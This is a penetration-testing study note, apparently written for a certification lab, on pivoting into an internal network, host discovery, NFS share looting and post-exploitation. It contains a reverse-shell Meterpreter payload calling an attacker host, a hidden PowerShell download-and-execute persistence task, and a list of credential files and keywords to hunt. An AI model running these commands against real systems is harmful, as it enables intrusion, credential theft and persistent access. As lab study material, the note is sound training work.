---
tags:
  - cpts
  - penetration-testing
  - internal-information-gathering
date: "2023-10-19"
status: complete
difficulty: intermediate
---

# Internal Information Gathering

> **🎯 Objective:** Transform an external foothold into comprehensive internal reconnaissance by establishing SSH/Metasploit pivoting, discovering live hosts, enumerating Active Directory infrastructure, and exploiting misconfigured services for credential harvesting and lateral movement preparation.

---

## 📋 Overview

**Internal Information Gathering** involves setting up pivoting methods to access the internal network, conducting host discovery, service enumeration, and identifying high-priority targets. This phase is crucial for gaining a deeper understanding of the internal network infrastructure and preparing for further exploitation.

### Key Concepts:
- **Pivoting Setup Methods**
- **Host Discovery Techniques**
- **Service Enumeration Strategies**
- **Credential Hunting**

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
# Establish SSH SOCKS proxy
ssh -D 8081 -i dmz01_key root@TARGET_IP

# Verify tunnel establishment
netstat -antp | grep 8081
```

### Service-Specific Enumeration
```bash
proxychains nmap -sT -p 21,22,80,8080 172.16.8.120
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| NFS misconfiguration (172.16.8.20) | Credentials exposed via anonymous access | High |
| Tomcat Manager brute force attempt failure (172.16.8.50) | Hardened authentication mechanism | Medium |
| Domain Controller NULL session denied (172.16.8.3) | Secure configuration prevents unauthorized access | Low |

### Misconfiguration Checklist
- [ ] NFS misconfiguration allowing anonymous access
- [ ] Tomcat Manager brute force attempt failure
- [ ] Domain Controller NULL session denial

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: SSH Dynamic Port Forwarding
```bash
# Establish SSH SOCKS proxy
ssh -D 8081 -i dmz01_key root@TARGET_IP

# Verify tunnel establishment
netstat -antp | grep 8081
```

### Attack Vector 2: Metasploit Autoroute Alternative
```bash
# Generate Meterpreter payload
msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=ATTACKER_IP LPORT=443 -f elf > shell.elf

# Transfer to target
scp -i dmz01_key shell.elf root@TARGET_IP:/tmp

# Setup multi/handler
use exploit/multi/handler
set payload linux/x86/meterpreter/reverse_tcp
set LHOST ATTACKER_IP
set LPORT 443
exploit

# Execute payload on target
chmod +x shell.elf && ./shell.elf

# Setup autoroute
use post/multi/manage/autoroute
set SESSION 1
set SUBNET 172.16.8.0
run
```

### Attack Vector 3: NFS Share Exploitation
```bash
# Mount NFS share (from pivot host)
mkdir /tmp/DEV01
mount -t nfs 172.16.8.20:/DEV01 /tmp/DEV01

# Share content analysis
ls -la /tmp/DEV01/
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Elevate privileges on target host
use post/multi/recon/local_exploit_suggester
set SESSION 1
run
```

### Persistence & Lateral Movement
```bash
# Maintain persistence and move laterally
use post/windows/manage/schedule_task
set TASK_NAME "update"
set COMMAND "powershell -w hidden -nop -c IEX (New-Object Net.WebClient).DownloadString('http://attacker_ip:8080/payload.ps1')"
run
```

---

## 🗺️ Exam Mental Model

```text
Internal Information Gathering -> Pivoting Setup -> Host Discovery -> Service Enumeration -> Credential Hunting -> Exploitation -> Post-Exploitation
```

> [!SUCCESS] Internal Information Gathering Rule of Thumb
> Always prioritize pivoting and reconnaissance before attempting to exploit services.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| SSH Dynamic Port Forwarding | Network traffic analysis, IDS/IPS signatures | Implement strict access controls, monitor for unusual activity |
| Metasploit Autoroute | Intrusion detection systems (IDS), network monitoring tools | Harden service configurations, restrict unnecessary services |
| NFS Share Exploitation | File integrity monitoring, network segmentation | Disable anonymous access, secure configuration files |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Establish pivoting methods to gain internal network access.
> 2. Conduct thorough host and service discovery using tools like Nmap and Metasploit.
> 3. Prioritize high-value targets for credential harvesting and exploitation.

---

## 🔗 Related Topics

- [[Internal Network Reconnaissance]]
- [[Pivoting Techniques]]
- [[Credential Harvesting]]

---

## 🧪 Practice

- [ ] HTB Room: Internal Information Gathering
- [ ] CTF Challenge: NFS Share Exploitation
- [ ] Reproduce exploit manually without tools